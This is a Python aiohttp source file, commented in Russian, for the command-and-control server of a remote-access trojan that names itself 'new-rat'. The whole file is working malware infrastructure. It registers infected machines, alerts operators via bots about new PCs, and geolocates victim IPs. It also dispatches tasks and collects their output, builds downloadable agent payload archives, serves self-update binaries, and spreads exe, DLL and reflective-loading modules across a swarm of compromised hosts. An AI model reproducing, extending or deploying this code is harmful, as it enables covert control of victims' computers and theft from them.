"""aiohttp-приложение C2: регистрация агентов, задачи, результаты, сборки."""
import logging
import secrets
import ssl
import aiohttp
from urllib.parse import urlparse

from aiohttp import web

from . import builder, config, modules, store

log = logging.getLogger("api")
MAX_BODY = 8 * 1024 * 1024
_bots = []  # пары (bot, chat_id) для уведомлений о новых ПК
_reg: dict[str, list[float]] = {}  # IP → времена регистраций


def _reg_ok(ip: str) -> bool:
    per_min = config.REG_PER_MIN
    import time
    now = time.time()
    arr = [t for t in _reg.get(ip, []) if now - t < 60]
    if len(arr) >= per_min:
        _reg[ip] = arr
        return False
    arr.append(now)
    _reg[ip] = arr
    return True


def register_bot(bot) -> None:
    for chat_id in config.ADMIN_IDS:
        _bots.append((bot, chat_id))


def ssl_ctx() -> ssl.SSLContext | None:
    if not (config.TLS_CERT and config.TLS_KEY):
        return None
    ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
    ctx.load_cert_chain(config.TLS_CERT, config.TLS_KEY)
    return ctx


def _qint(request: web.Request, name: str, default: int, lo: int, hi: int) -> int:
    try:
        v = int(request.query.get(name, default))
    except (TypeError, ValueError):
        return default
    return max(lo, min(v, hi))


def client_ip(request: web.Request) -> str:
    if config.TRUST_PROXY:
        fwd = request.headers.get("X-Forwarded-For", "")
        # последний адрес добавил ближайший к нам прокси, его и берём
        ip = fwd.split(",")[-1].strip() if fwd else ""
        if ip:
            return ip[:64]
    return request.remote or ""


def _secret_ok(given: str) -> bool:
    return bool(config.HOST_SECRET) and secrets.compare_digest(given, config.HOST_SECRET)


@web.middleware
async def auth(request: web.Request, handler):
    if request.path == "/healthz":
        return await handler(request)
    if _secret_ok(request.headers.get("X-Secret", "")):
        return await handler(request)
    # агент после регистрации ходит со своим токеном
    agent_secret = request.headers.get("X-Key", "")
    agent_id = request.match_info.get("agent_id", "")
    if agent_secret and agent_id and secrets.compare_digest(agent_secret, await store.token_for(agent_id) or ""):
        return await handler(request)
    raise web.HTTPUnauthorized(text="bad secret")


@web.middleware
async def errors(request: web.Request, handler):
    try:
        return await handler(request)
    except web.HTTPException as exc:
        if exc.content_type == "application/json":
            raise
        # json_response сам ставит Content-Type — из заголовков исключения его убираем
        headers = {k: v for k, v in exc.headers.items() if k.lower() != "content-type"}
        return web.json_response({"error": exc.reason}, status=exc.status, headers=headers)
    except Exception as exc:
        log.exception("handler")
        return web.json_response({"error": str(exc)[:300]}, status=500)


async def health(_: web.Request) -> web.Response:
    return web.json_response({"ok": True, "version": config.AGENT_VERSION})


async def _json(request: web.Request) -> dict:
    try:
        return await request.json()
    except (ValueError, TypeError):
        raise web.HTTPBadRequest(reason="invalid json")


async def country_of(ip: str) -> str:
    if not config.GEO or ip.startswith(("10.", "192.168.", "127.")):
        return ""
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=2)) as sess:
            async with sess.get(f"http://ip-api.com/json/{ip}?fields=countryCode") as r:
                if r.status == 200:
                    return (await r.json()).get("countryCode", "")[:8]
    except Exception:
        pass
    return ""


async def register(request: web.Request) -> web.Response:
    if not _reg_ok(client_ip(request)):
        return web.json_response({"error": "too many"}, status=429)
    data = await _json(request)
    token = secrets.token_hex(24)
    ip = client_ip(request)
    res = await store.register(data, ip, token)
    if res["new"]:
        c = await country_of(ip)
        if c:
            await store.set_country(res["id"], c)
    if res["new"]:
        agent = await store.get_agent(res["id"])
        for bot, chat_id in _bots:
            try:
                await bot.notify_new_agent(chat_id, agent)
            except Exception:
                log.exception("notify")
    return web.json_response({"id": res["id"], "token": token})


async def task(request: web.Request) -> web.Response:
    t = await store.next_task(request.match_info["agent_id"])
    return web.json_response({"task": t})


def _to_int(value, default: int = 0) -> int:
    try:
        return int(value)
    except (TypeError, ValueError):
        return default


async def result(request: web.Request) -> web.Response:
    data = await _json(request)
    task_id = str(data.get("task_id", ""))
    t = await store.get_task(task_id)
    if t is None:
        return web.json_response({"error": "unknown task"}, status=404)
    agent = request.match_info.get("agent_id")
    if agent and t["agent_id"] != agent:
        return web.json_response({"error": "foreign task"}, status=403)
    index = data.get("index")
    if index is not None:
        idx = _to_int(index, 0)
        total = _to_int(data.get("total"))
        if not 0 <= idx < config.MAX_PARTS or total > config.MAX_PARTS:
            return web.json_response({"error": "index/total вне лимита"}, status=400)
        parts = await store.save_part(task_id, idx, total, str(data.get("output") or ""))
        return web.json_response({"ok": True, "complete": bool(parts)})
    await store.save_result(task_id, data.get("output"), data.get("error") or None)
    return web.json_response({"ok": True})


async def build(request: web.Request) -> web.Response:
    url = request.query.get("url") or None
    if url and urlparse(url).scheme not in {"http", "https"}:
        return web.json_response({"error": "url: только http/https"}, status=400)
    try:
        data = await builder.build_zip(url)
    except builder.BuildError as exc:
        return web.Response(status=500, text=str(exc))
    return web.Response(
        body=data,
        content_type="application/zip",
        headers={"Content-Disposition": 'attachment; filename="new-rat-agent.zip"'},
    )


async def agent_latest(request: web.Request) -> web.Response:
    """Свежий собранный exe для самообновления (тот же, что кладёт builder)."""
    binary = builder.local_binary()
    if binary is None:
        return web.json_response({"error": "нет сборки"}, status=404)
    return web.Response(body=binary.read_bytes(), content_type="application/octet-stream",
                        headers={"X-Version": config.AGENT_VERSION})


async def agents(request: web.Request) -> web.Response:
    limit = _qint(request, "limit", 50, 1, 200)
    offset = _qint(request, "offset", 0, 0, 1 << 30)
    rows = await store.list_agents(limit, offset)
    if request.query.get("online"):
        import time
        now = int(time.time())
        rows = [r for r in rows if now - r["last_seen"] < 15]
    if request.query.get("flag"):
        rows = [r for r in rows if r["flag"]]
    return web.json_response({"agents": [dict(r) for r in rows], "total": await store.count_agents()})


async def agent_note(request: web.Request) -> web.Response:
    data = await _json(request)
    await store.set_note(request.match_info["agent_id"], str(data.get("note", "")), str(data.get("flag", "")))
    return web.json_response({"ok": True})


# ---------- модули / рой ----------

async def module_upload(request: web.Request) -> web.Response:
    name = (request.query.get("name") or "module").strip()[:64]
    version = (request.query.get("version") or "0.1.0").strip()[:32]
    kind = (request.query.get("kind") or "exe").strip().lower()[:8]
    if kind not in {"exe", "dll", "reflect"}:
        return web.json_response({"error": "kind: exe|dll|reflect"}, status=400)
    blob = await request.read()
    try:
        manifest = await modules.store_module(name, blob, version, kind)
    except modules.ModuleError as exc:
        return web.json_response({"error": str(exc)}, status=400)
    return web.json_response(
        {"module_id": manifest["module_id"], "pub": manifest["pub"], "tree_hash": manifest["tree_hash"], "chunks": manifest["chunks"]}
    )


async def module_list(_: web.Request) -> web.Response:
    return web.json_response({"modules": [dict(r) for r in await modules.list_modules()]})


async def module_delete(request: web.Request) -> web.Response:
    if not await modules.delete_module(request.match_info["module_id"]):
        return web.json_response({"error": "unknown module"}, status=404)
    return web.json_response({"ok": True})


async def module_meta(request: web.Request) -> web.Response:
    m = await modules.meta(request.match_info["module_id"])
    if m is None:
        return web.json_response({"error": "unknown module"}, status=404)
    return web.json_response(m)


async def module_chunk(request: web.Request) -> web.Response:
    module_id = request.match_info["module_id"]
    try:
        n = int(request.match_info["n"])
    except ValueError:
        return web.json_response({"error": "bad chunk"}, status=400)
    found = await modules.chunk(module_id, n)
    if found is None:
        return web.json_response({"error": "unknown chunk"}, status=404)
    data, value = found
    # метрика сида: сервер сам считает сбои
    if request.query.get("bad"):
        agent_id = request.query.get("agent") or ""
        if agent_id:
            await modules.bad_peer(module_id, n, agent_id)
    return web.Response(body=data, content_type="application/octet-stream", headers={"X-BLAKE3": value})


async def swarm_announce(request: web.Request) -> web.Response:
    data = await _json(request)
    module_id = str(data.get("module_id", ""))
    try:
        indices = [int(x) for x in data.get("chunks", [])]
    except (TypeError, ValueError):
        return web.json_response({"error": "chunks: int[]"}, status=400)
    agent_id = request.match_info["agent_id"]
    accepted = await modules.announce(agent_id, module_id, indices)
    if not accepted:
        return web.json_response({"error": "unknown module"}, status=404)
    return web.json_response({"ok": True, "accepted": accepted})


async def swarm_serve(request: web.Request) -> web.Response:
    """Отметка «работаю сид-бордом»: last_seen и публичный base URL сида (если есть)."""
    agent_id = request.match_info["agent_id"]
    base = (request.query.get("base") or "").strip()
    if base.startswith(("http://", "https://")):
        await store.set_base_url(agent_id, base)
    await store.touch(agent_id)
    return web.json_response({"ok": True})


async def agent_one(request: web.Request) -> web.Response:
    a = await store.get_agent(request.match_info["agent_id"])
    if a is None:
        return web.json_response({"error": "unknown agent"}, status=404)
    return web.json_response({"agent": dict(a)})


async def agent_tasks(request: web.Request) -> web.Response:
    rows = await store.history(request.match_info["agent_id"])
    return web.json_response({"tasks": [dict(r) for r in rows]})


def make_app() -> web.Application:
    app = web.Application(middlewares=[errors, auth], client_max_size=MAX_BODY)
    app.router.add_get("/healthz", health)
    app.router.add_post("/api/register", register)
    app.router.add_get("/api/task/{agent_id}", task)
    app.router.add_post("/api/result/{agent_id}", result)
    app.router.add_get("/api/build", build)
    app.router.add_get("/api/agent/latest", agent_latest)
    app.router.add_get("/api/agents", agents)
    app.router.add_get("/api/agents/{agent_id}/tasks", agent_tasks)
    app.router.add_get("/api/agents/{agent_id}", agent_one)
    app.router.add_post("/api/agents/{agent_id}/note", agent_note)
    # модули: загрузка/каталог/мета/чанки, рой
    app.router.add_post("/api/modules", module_upload)
    app.router.add_get("/api/modules", module_list)
    app.router.add_delete("/api/modules/{module_id}", module_delete)
    app.router.add_get("/api/swarm/meta/{module_id}", module_meta)
    app.router.add_get("/api/swarm/chunk/{module_id}/{n}", module_chunk)
    app.router.add_post("/api/swarm/announce/{agent_id}", swarm_announce)
    app.router.add_post("/api/swarm/serve/{agent_id}", swarm_serve)
    app.router.add_get("/", lambda _: web.Response(text="new-rat " + config.AGENT_VERSION))
    return app
